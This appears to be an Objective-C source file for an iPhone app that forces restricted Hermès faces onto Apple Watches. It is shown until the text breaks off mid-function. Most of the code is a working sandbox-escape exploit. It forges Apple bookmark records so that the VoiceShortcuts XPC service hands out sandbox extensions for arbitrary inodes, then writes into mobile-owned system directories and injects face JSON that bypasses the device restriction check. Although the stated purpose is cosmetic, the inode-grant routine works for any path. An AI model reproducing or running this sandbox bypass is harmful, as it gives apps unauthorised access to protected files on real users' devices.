#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <string.h>
#import <sys/stat.h>
#import <unistd.h>

// HermesFaceSync installs the two Hermès face bundles shipped in watchOS 27.3
// (Hermès Faubourg Party 2025 and Hermès Fathom and Wonder 2026) by writing
// the paired-watch face store and queueing AddFace/SelectFace sync messages
// for nanotimekitcompaniond.
//
// On watchOS 27.3 (24S310) the MobileGestalt cache write used by the original
// HermesEnabler is refused by MobileContainerManager, so the Hermès faces
// cannot be enabled by spoofing DeviceBrand. The watch's incoming face-sync
// decoder (NTKDCompanionSyncWrapper -> _NTKDFaceFromPayloadPath) does not run
// NTKCanAddWatchFace, and a style-44 face JSON with "forMigration": true makes
// the bundle lookup pass forMigration=YES, bypassing isRestrictedForDevice:.
// The face classes of the two 2025/2026 bundles override -faceViewClass and
// return their view class directly, so they render once installed.
//
// Reaching the Mobile-owned NanoTimeKit store from the iPhone app uses the
// VoiceShortcuts bookmark-resolution primitive (resolveBookmarkData:completion:)
// together with FileProvider.LocalStorage fid=<inode> bookmarks. The helper
// below obtains a sandbox extension for a mobile-owned directory inode.

static NSString *const kHFSRoot = @"/private/var/mobile/Library/NanoTimeKit";
static NSString *const kHFSHermes2025UUID = @"F2F3F4F5-2222-4333-8444-555555555555";
static NSString *const kHFSHermes2026UUID = @"F1F2F3F4-1111-4222-8333-444444444444";

static NSString *const kHFSLastNonHermesUUIDKey = @"HFSLastNonHermesUUID";

static BOOL HFSIsHermesFaceUUID(NSString *uuid) {
    return [uuid isEqualToString:kHFSHermes2025UUID] || [uuid isEqualToString:kHFSHermes2026UUID];
}
static NSNumber *HFSStyleForUUID(NSArray *manifest, NSString *uuid) {
    for (id e in manifest) if ([e isKindOfClass:[NSDictionary class]] && [e[@"uuid"] isEqual:uuid]) return e[@"style"];
    return nil;
}

static BOOL HFSManifestHasUUID(NSArray *manifest, NSString *uuid);

@protocol HFSVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(id wrapper, NSData *bookmark, NSError *error))completion;
@end

static NSString *HFSLogPath(void) {
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    [[NSFileManager defaultManager] createDirectoryAtPath:docs withIntermediateDirectories:YES attributes:nil error:nil];
    return [docs stringByAppendingPathComponent:@"hermes_face_sync.log"];
}

static void HFSLog(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[HermesFaceSync] %@", line);
    NSString *path = HFSLogPath();
    NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:path];
    if (!fh) {
        [[NSFileManager defaultManager] createFileAtPath:path contents:nil attributes:nil];
        fh = [NSFileHandle fileHandleForWritingAtPath:path];
    }
    if (fh) {
        [fh seekToEndOfFile];
        [fh writeData:[[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding]];
        [fh closeFile];
    }
}

#pragma mark - Bookmark TOC rebuild

// Apple's bookmark data is a binary plist-like structure of TOC pages at the
// end of the blob. Record 0x2070 holds the FileProvider identifier. We patch
// only that record of a carrier bookmark to address another inode on the
// local storage provider.

static uint32_t HFSBM32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { if (ok) *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t HFSBMFindKey(NSData *d, uint32_t hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = HFSBM32(d, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = (NSUInteger)hdr + tocOff;
        uint32_t next = HFSBM32(d, t + 12, &ok);
        uint32_t count = HFSBM32(d, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = HFSBM32(d, e, &ok);
            uint32_t off = HFSBM32(d, e + 4, &ok);
            if (!ok) break;
            if (k == key) return off;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static NSData *HFSBMRecord(NSData *d, uint32_t key) {
    BOOL ok = YES;
    uint32_t hdr = HFSBM32(d, 12, &ok);
    if (!ok) return nil;
    uint32_t off = HFSBMFindKey(d, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = (NSUInteger)hdr + off;
    uint32_t len = HFSBM32(d, base, &ok);
    if (!ok || base + 8 + len > d.length) return nil;
    return [d subdataWithRange:NSMakeRange(base + 8, len)];
}

static uint32_t HFSBMAppend(NSMutableData *body, uint32_t type, const void *bytes, uint32_t len) {
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len), t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:bytes length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t HFSBMEmit(NSData *src, uint32_t hdr, uint32_t oldOff, NSMutableData *body,
                          NSMutableDictionary *memo, uint32_t leafOff, NSData *leaf, uint32_t leafType, BOOL *bad) {
    if (*bad) return 0;
    if (oldOff == leafOff && leaf) {
        return HFSBMAppend(body, leafType, leaf.bytes, (uint32_t)leaf.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;
    BOOL ok = YES;
    NSUInteger base = (NSUInteger)hdr + oldOff;
    uint32_t len = HFSBM32(src, base, &ok);
    uint32_t type = HFSBM32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }
    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = HFSBM32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(HFSBMEmit(src, hdr, c, body, memo, leafOff, leaf, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) { uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue); [offs appendBytes:&v length:4]; }
        newOff = HFSBMAppend(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = HFSBMAppend(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

static NSData *HFSBRebuild(NSData *src, uint32_t key, NSData *newRec, uint32_t newType) {
    BOOL ok = YES;
    uint32_t hdr = HFSBM32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = HFSBMFindKey(src, hdr, key);
    NSMutableArray *tocIDs = [NSMutableArray array], *tocEntries = [NSMutableArray array];
    uint32_t tocOff = HFSBM32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = (NSUInteger)hdr + tocOff;
        uint32_t tid = HFSBM32(src, t + 8, &ok), next = HFSBM32(src, t + 12, &ok), count = HFSBM32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = HFSBM32(src, e, &ok), o = HFSBM32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) return nil;
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }
    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue], o = [kv[1] unsignedIntValue];
            uint32_t n = HFSBMEmit(src, hdr, o, body, memo, targetOff, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }
    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count, size = 20 + count * 12 - 8, magic = 0xfffffffe;
        uint32_t tid = [tocIDs[i] unsignedIntValue], next = 0, v;
        v = OSSwapHostToLittleInt32(size);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);    [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count);  [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4) withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];
    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

#pragma mark - VoiceShortcuts / FileProvider access

static NSXPCConnection *gHFSConn = nil;
static id gHFSProxy = nil;              // VCVoiceShortcutManagerAccessWrapper remote proxy
static NSData *gHFSCarrierBookmark = nil;
static NSString *gHFSBlob = nil;
static NSMutableArray<NSNumber *> *gHFSScopeHandles = nil;
static int64_t (*gHFSConsume)(const char *) = NULL;

static void HFSKeepScope(NSData *scope) {
    if (!scope.length) return;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    int64_t h = gHFSConsume ? gHFSConsume((const char *)z.bytes) : -999;
    HFSLog(@"scope consumed len=%lu handle=%lld", (unsigned long)scope.length, (long long)h);
    if (h >= 0) {
        if (!gHFSScopeHandles) gHFSScopeHandles = [NSMutableArray array];
        [gHFSScopeHandles addObject:@(h)];
    }
}

static NSData *HFSResolveBookmark(NSData *bm, NSString **outURL, NSString **outErr) {
    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    if (!gHFSProxy) { if (outErr) *outErr = @"no VoiceShortcuts proxy"; return nil; }
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    @try {
        [(id<HFSVoiceShortcuts>)gHFSProxy resolveBookmarkData:bm completion:^(id w, NSData *b, NSError *e) {
            if (w) {
                @try { scope = [w valueForKey:@"scope"]; resolved = [[w valueForKey:@"url"] path]; } @catch (NSException *ex) { xerr = ex.reason; }
            }
            if (e) xerr = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code, e.localizedDescription];
            dispatch_semaphore_signal(sem);
        }];
    } @catch (NSException *ex) { if (outErr) *outErr = ex.reason; return nil; }
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 4 * NSEC_PER_SEC)) != 0) {
        if (outErr) *outErr = @"timeout";
        return nil;
    }
    if (outURL) *outURL = resolved;
    if (outErr) *outErr = xerr;
    return scope;
}

static BOOL HFSConnect(NSString **outErr) {
    if (gHFSProxy && gHFSBlob) return YES;
    const char *fwPaths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) dlopen(fwPaths[i], RTLD_NOW);
    gHFSConsume = (int64_t (*)(const char *))dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!gHFSConsume) { HFSLog(@"sandbox_extension_consume missing"); if (outErr) *outErr = @"Sandbox extension API unavailable."; return NO; }

    if (!gHFSConn) {
        SEL initSel = NSSelectorFromString(@"initWithMachServiceName:options:");
        gHFSConn = ((id(*)(id,SEL,NSString*,NSUInteger))objc_msgSend)([NSXPCConnection alloc], initSel, @"com.apple.siri.VoiceShortcuts.xpc", 0);
        Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
        NSXPCInterface *iface = real ? [NSXPCInterface interfaceWithProtocol:real] : [NSXPCInterface interfaceWithProtocol:@protocol(HFSVoiceShortcuts)];
        gHFSConn.remoteObjectInterface = iface;
        [gHFSConn resume];
        gHFSProxy = [gHFSConn remoteObjectProxyWithErrorHandler:^(NSError *e) {
            HFSLog(@"VoiceShortcuts proxy error: %@ %ld %@", e.domain, (long)e.code, e.localizedDescription);
        }];
    }
    if (!gHFSProxy) { if (outErr) *outErr = @"Could not connect to the VoiceShortcuts bookmark service."; return NO; }

    NSString *md = @"/private/var/mobile/Library/Mobile Documents";
    NSError *be = nil;
    NSData *bmMD = [[NSURL fileURLWithPath:md] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&be];
    NSString *rurl = nil, *rerr = nil;
    NSData *scopeMD = bmMD.length ? HFSResolveBookmark(bmMD, &rurl, &rerr) : nil;
    if (scopeMD.length) HFSKeepScope(scopeMD);
    HFSLog(@"Mobile Documents resolve url=%@ err=%@ scopeLen=%lu", rurl, rerr ?: @"(none)", (unsigned long)scopeMD.length);

    NSString *carrierPath = [md stringByAppendingPathComponent:@"com~apple~CloudDocs"];
    struct stat cst = {0};
    if (lstat(carrierPath.fileSystemRepresentation, &cst) != 0) {
        DIR *d = opendir(md.fileSystemRepresentation);
        if (d) {
            struct dirent *de;
            while ((de = readdir(d))) {
                if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
                carrierPath = [md stringByAppendingPathComponent:[NSString stringWithUTF8String:de->d_name]];
                break;
            }
            closedir(d);
        }
    }
    NSData *carrier = [[NSURL fileURLWithPath:carrierPath] bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&be];
    NSData *fpidRec = carrier ? HFSBMRecord(carrier, 0x2070) : nil;
    NSString *fpid = fpidRec ? [[NSString alloc] initWithData:fpidRec encoding:NSUTF8StringEncoding] : nil;
    NSArray *parts = [fpid componentsSeparatedByString:@"/"];
    NSString *blob = parts.count >= 4 ? parts[1] : nil;
    HFSLog(@"carrier=%@ fpid=%@ blob=%@ err=%@", carrierPath, fpid, blob, be);
    if (!carrier || !blob) { if (outErr) *outErr = @"Could not create a bookmark carrier in Mobile Documents. iCloud Drive must be enabled on the iPhone."; return NO; }
    gHFSCarrierBookmark = carrier;
    gHFSBlob = blob;
    return YES;
}

static BOOL HFSGrantInode(unsigned long long ino) {
    if (!gHFSBlob || !gHFSCarrierBookmark) return NO;
    NSString *nfpid = [NSString stringWithFormat:@"fp:/%@/com.apple.FileProvider.LocalStorage//fid=%llu", gHFSBlob, ino];
    NSData *forged = HFSBRebuild(gHFSCarrierBookmark, 0x2070, [nfpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
    if (!forged) { HFSLog(@"rebuild bookmark failed for ino=%llu", ino); return NO; }
    NSString *u = nil, *e = nil;
    NSData *scope = HFSResolveBookmark(forged, &u, &e);
    if (!scope.length) { HFSLog(@"fid grant failed ino=%llu url=%@ err=%@", ino, u, e); return NO; }
    HFSKeepScope(scope);
    return YES;
}

static BOOL HFSGrantPath(NSString *path) {
    struct stat st = {0};
    if (lstat(path.fileSystemRepresentation, &st) != 0) {
        HFSLog(@"lstat failed for %@ errno=%d", path, errno);
        return NO;
    }
    return HFSGrantInode(st.st_ino);
}

static NSArray<NSString *> *HFSListDirectory(NSString *path) {
    DIR *d = opendir(path.fileSystemRepresentation);
    if (!d) { HFSLog(@"opendir failed for %@ errno=%d", path, errno); return nil; }
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    struct dirent *de;
    while ((de = readdir(d))) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, "..")) continue;
        [out addObject:[NSString stringWithUTF8String:de->d_name]];
    }
    closedir(d);
    return out;
}

static BOOL HFSWriteFile(NSString *path, NSData *data) {
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) { HFSLog(@"write open failed %@ errno=%d", path, errno); return NO; }
    ssize_t w = write(fd, data.bytes, data.length);
    int e = errno;
    close(fd);
    if (w != (ssize_t)data.length) HFSLog(@"short write %@ w=%zd len=%lu errno=%d", path, w, (unsigned long)data.length, e);
    return w == (ssize_t)data.length;
}

#pragma mark - Payload helpers

static uint32_t HFSCRC32(const uint8_t *p, size_t len) {
    static uint32_t table[256];
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        for (uint32_t i = 0; i < 256; i++) {
            uint32_t c = i;
            for (int k = 0; k < 8; k++) c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
            table[i] = c;
        }
    });
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++) crc = table[(crc ^ p[i]) & 0xFF] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

static void HFSAppendLE16(NSMutableData *d, uint16_t v) {
    uint8_t b[2] = { (uint8_t)(v & 0xFF), (uint8_t)(v >> 8) };
    [d appendBytes:b length:2];
}
static void HFSAppendLE32(NSMutableData *d, uint32_t v) {
    uint8_t b[4] = { (uint8_t)(v & 0xFF), (uint8_t)((v >> 8) & 0xFF), (uint8_t)((v >> 16) & 0xFF), (uint8_t)(v >> 24) };
    [d appendBytes:b length:4];
}

// Minimal single-entry, stored (uncompressed) ZIP writer. The watch extracts
// face payloads with libarchive, which only needs a standard ZIP directory.
static NSData *HFSZipSingleFile(NSString *name, NSData *content) {
    NSData *nameData = [name dataUsingEncoding:NSUTF8StringEncoding];
    uint32_t crc = HFSCRC32(content.bytes, content.length);
    uint32_t size = (uint32_t)content.length;

    NSCalendar *cal = [NSCalendar calendarWithIdentifier:NSCalendarIdentifierGregorian];
    NSDateComponents *c = [cal components:NSCalendarUnitYear | NSCalendarUnitMonth | NSCalendarUnitDay | NSCalendarUnitHour | NSCalendarUnitMinute | NSCalendarUnitSecond fromDate:[NSDate date]];
    uint16_t dosTime = (uint16_t)((c.hour << 11) | (c.minute << 5) | (c.second / 2));
    uint16_t dosDate = (uint16_t)(((c.year - 1980) << 9) | (c.month << 5) | c.day);

    NSMutableData *zip = [NSMutableData data];
    // Local file header
    HFSAppendLE32(zip, 0x04034b50);
    HFSAppendLE16(zip, 20);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, dosTime);
    HFSAppendLE16(zip, dosDate);
    HFSAppendLE32(zip, crc);
    HFSAppendLE32(zip, size);
    HFSAppendLE32(zip, size);
    HFSAppendLE16(zip, (uint16_t)nameData.length);
    HFSAppendLE16(zip, 0);
    [zip appendData:nameData];
    [zip appendData:content];

    uint32_t cdOffset = (uint32_t)zip.length;
    // Central directory header
    HFSAppendLE32(zip, 0x02014b50);
    HFSAppendLE16(zip, 20);
    HFSAppendLE16(zip, 20);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, dosTime);
    HFSAppendLE16(zip, dosDate);
    HFSAppendLE32(zip, crc);
    HFSAppendLE32(zip, size);
    HFSAppendLE32(zip, size);
    HFSAppendLE16(zip, (uint16_t)nameData.length);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE32(zip, 0);
    HFSAppendLE32(zip, 0);
    [zip appendData:nameData];

    uint32_t cdSize = (uint32_t)zip.length - cdOffset;
    // End of central directory
    HFSAppendLE32(zip, 0x06054b50);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 0);
    HFSAppendLE16(zip, 1);
    HFSAppendLE16(zip, 1);
    HFSAppendLE32(zip, cdSize);
    HFSAppendLE32(zip, cdOffset);
    HFSAppendLE16(zip, 0);
    return zip;
}

static NSData *HFSZipFaceJSON(NSString *jsonString) {
    NSData *json = [jsonString dataUsingEncoding:NSUTF8StringEncoding];
    return HFSZipSingleFile(@"face.json", json);
}

static NSData *HFSSelectFacePayload(NSString *uuidString) {
    // NTKDPayloadDataFromSelectedUUID returns the UTF-8 bytes of the NSUUID's
    // uppercase UUIDString.
    NSUUID *u = [[NSUUID alloc] initWithUUIDString:uuidString];
    return u ? [[u.UUIDString dataUsingEncoding:NSUTF8StringEncoding] copy] : nil;
}

#pragma mark - Enable all Hermès faces

static BOOL gHFSFacesDidChange = NO;

int HFSEnableAllHermesFacesDidChange(void) { return gHFSFacesDidChange ? 1 : 0; }

static NSString *HFSFindWatchUUID(NSString *perDeviceStores) {
    NSArray<NSString *> *names = HFSListDirectory(perDeviceStores);
    if (!names.count) return nil;
    NSString *overrideUUID = [[NSUserDefaults standardUserDefaults] stringForKey:@"HFSWatchUUID"];
    if (overrideUUID.length && [names containsObject:overrideUUID]) return overrideUUID;
    NSString *best = nil;
    NSString *fallback = nil;
    struct timespec bestTime = {0, 0};
    for (NSString *name in names) {
        NSString *dir = [perDeviceStores stringByAppendingPathComponent:name];
        NSString *manifest = [dir stringByAppendingPathComponent:@"LibraryFaces/manifest.plist"];
        struct stat st = {0};
        if (lstat(manifest.fileSystemRepresentation, &st) == 0) {
            if (!best || st.st_mtimespec.tv_sec > bestTime.tv_sec ||
                (st.st_mtimespec.tv_sec == bestTime.tv_sec && st.st_mtimespec.tv_nsec > bestTime.tv_nsec)) {
                best = name;
                bestTime = st.st_mtimespec;
            }
        } else if (!fallback) {
            struct stat lst = {0};
            if (lstat([dir stringByAppendingPathComponent:@"LibraryFaces"].fileSystemRepresentation, &lst) == 0) {
                fallback = name;
            }
        }
    }
    if (!best) best = fallback;
    if (names.count > 1) HFSLog(@"multiple per-device stores found (%lu); selected %@ (set HFSWatchUUID to override)", (unsigned long)names.count, best);
    return best;
}

static NSString *HFSEnableAllHermesFacesImpl(void) {
    @autoreleasepool {
        gHFSFacesDidChange = NO;
        HFSLog(@"=== enable all Hermès faces ===");
        NSString *connectErr = nil;
        if (!HFSConnect(&connectErr)) {
            return connectErr ?: @"Could not connect to the system bookmark service.";
        }
        NSString *perDeviceStores = [kHFSRoot stringByAppendingPathComponent:@"CollectionStores/PerDeviceStores"];
        if (!HFSGrantPath(perDeviceStores)) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *watchUUID = HFSFindWatchUUID(perDeviceStores);
        if (!watchUUID) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *libBase = [[perDeviceStores stringByAppendingPathComponent:watchUUID] stringByAppendingPathComponent:@"LibraryFaces"];
        NSString *syncDir = [[kHFSRoot stringByAppendingPathComponent:@"Sync"] stringByAppendingPathComponent:watchUUID];
        NSString *msgPayloads = [[kHFSRoot stringByAppendingPathComponent:@"Sync"] stringByAppendingPathComponent:@"MessagePayloads"];
        BOOL gLib = HFSGrantPath(libBase);
        BOOL gSync = HFSGrantPath(syncDir);
        BOOL gPayloads = HFSGrantPath(msgPayloads);
        HFSLog(@"watchUUID=%@ lib=%d sync=%d payloads=%d", watchUUID, gLib, gSync, gPayloads);
        if (!gLib || !gSync || !gPayloads) {
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }

        NSArray<NSDictionary *> *faces = @[
            @{@"uuid": kHFSHermes2026UUID,
              @"name": @"Hermès – Fathom and Wonder (2026)",
              @"json": @"{\"bundle id\":\"com.apple.NTKHermes2026FaceBundle\",\"analytics id\":\"hermes2026\",\"face type\":\"bundle\",\"forMigration\":true,\"version\":4}"},
            @{@"uuid": kHFSHermes2025UUID,
              @"name": @"Hermès – Faubourg Party (2025)",
              @"json": @"{\"bundle id\":\"com.apple.NTKHermes2025FaceBundle\",\"analytics id\":\"hermes2025\",\"face type\":\"bundle\",\"forMigration\":true,\"version\":4}"},
        ];
        // Selecting either injected Hermès face crashes ClockFace on non-Hermès
        // hardware. NTKFaceViewController -_homeScreenClockViewClass uses the
        // restricted-aware bundle lookup (forMigration = 0), which returns nil
        // because Hermes2025Face/Hermes2026Face implement +isRestrictedForDevice:
        // and reject a non-Hermès collectionType. SmartStackUI then falls back to
        // its default CLKUIDigitalClockView and applies the face view's analog
        // CLKUIAnalogTimeViewConfiguration to it, raising
        // "-[CLKUIAnalogTimeViewConfiguration activeTickColor]: unrecognized
        // selector" in a loop. Install the faces into the library and leave a
        // non-Hermès face selected; selecting one stays opt-in via HFSSelectUUID.
        NSString *overrideUUID = [[NSUserDefaults standardUserDefaults] stringForKey:@"HFSSelectUUID"];

        NSString *manifestPath = [libBase stringByAppendingPathComponent:@"manifest.plist"];
        NSData *md = [NSData dataWithContentsOfFile:manifestPath];
        NSMutableArray *manifest = md.length ? [[NSPropertyListSerialization propertyListWithData:md options:NSPropertyListMutableContainers format:NULL error:nil] mutableCopy] : nil;
        if (![manifest isKindOfClass:[NSMutableArray class]]) {
            HFSLog(@"manifest read failed path=%@ errno=%d", manifestPath, errno);
            return @"We couldn’t load your watch faces. Make sure your Apple Watch is paired, then open the Watch app on your iPhone and try again.";
        }
        NSString *seqPath = [libBase stringByAppendingPathComponent:@"sequence-id.string"];
        long seq = [[NSString stringWithContentsOfFile:seqPath encoding:NSUTF8StringEncoding error:nil] longLongValue];
        if (seq <= 0) seq = 1;
        NSDictionary *status = [NSDictionary dictionaryWithContentsOfFile:[syncDir stringByAppendingPathComponent:@"store-status.plist"]];
        long statusSeq = [status[@"sequence-id"] respondsToSelector:@selector(longValue)] ? [status[@"sequence-id"] longValue] : 0;
        NSString *curSelected = [NSString stringWithContentsOfFile:[libBase stringByAppendingPathComponent:@"selected-uuid.string"] encoding:NSUTF8StringEncoding error:nil];
        HFSLog(@"manifest=%lu seq=%ld statusSeq=%ld selected=%@", (unsigned long)manifest.count, seq, statusSeq, curSelected);
        // Remember the face that was active before we switch to Hermès so the
        // disable action can restore it without guessing.
        if (curSelected.length && !HFSIsHermesFaceUUID(curSelected)) {
            [[NSUserDefaults standardUserDefaults] setObject:curSelected forKey:kHFSLastNonHermesUUIDKey];
        }
        NSString *targetUUID = nil;
        if (overrideUUID.length) {
            targetUUID = overrideUUID;
        } else if (curSelected.length && !HFSIsHermesFaceUUID(curSelected) && [HFSStyleForUUID(manifest, curSelected) integerValue] != 44) {
            targetUUID = curSelected;
        } else {
            NSString *saved = [[NSUserDefaults standardUserDefaults] stringForKey:kHFSLastNonHermesUUIDKey];
            if (saved.length && !HFSIsHermesFaceUUID(saved) && HFSManifestHasUUID(manifest, saved) && [HFSStyleForUUID(manifest, saved) integerValue] != 44) {
                targetUUID = saved;
            } else {
                for (id entry in manifest) {
                    if ([entry isKindOfClass:[NSDictionary class]] &&
                        [entry[@"uuid"] isKindOfClass:[NSString class]] &&
                        !HFSIsHermesFaceUUID(entry[@"uuid"]) && [entry[@"style"] integerValue] != 44) {
                        targetUUID = entry[@"uuid"];
                        break;
                    }
                }
            }
        }

        NSMutableArray<NSDictionary *> *added = [NSMutableArray array];
        BOOL manifestDirty = NO;
        for (NSDictionary *f in faces) {
            NSString *uuid = f[@"uuid"];
            BOOL present = NO;
            for (NSDictionary *e in manifest) {
                if ([e isKindOfClass:[NSDictionary class]] && [e[@"uuid"] isEqual:uuid]) { present = YES; break; }
            }
            NSString *fdir = [[libBase stringByAppendingPathComponent:@"Faces"] stringByAppendingPathComponent:uuid];
            NSString *fjsonPath = [fdir stringByAppendingPathComponent:@"face.json"];
            if (!present) {
                seq += 1;
                [manifest addObject:@{@"style": @44, @"uuid": uuid}];
                mkdir([[libBase stringByAppendingPathComponent:@"Faces"] fileSystemRepresentation], 0755);
                mkdir(fdir.fileSystemRepresentation, 0755);
                NSString *s = [NSString stringWithFormat:@"%ld", seq];
                BOOL w1 = HFSWriteFile(fjsonPath, [f[@"json"] dataUsingEncoding:NSUTF8StringEncoding]);
                HFSWriteFile([fdir stringByAppendingPathComponent:@"added-sequence-id.string"], [s dataUsingEncoding:NSUTF8StringEncoding]);
                HFSWriteFile([fdir stringByAppendingPathComponent:@"configuration-sequence-id.string"], [s dataUsingEncoding:NSUTF8StringEncoding]);
                HFSLog(@"add %@ seq=%ld facejson=%d", uuid, seq, w1);
                [added addObject:f];
                manifestDirty = YES;
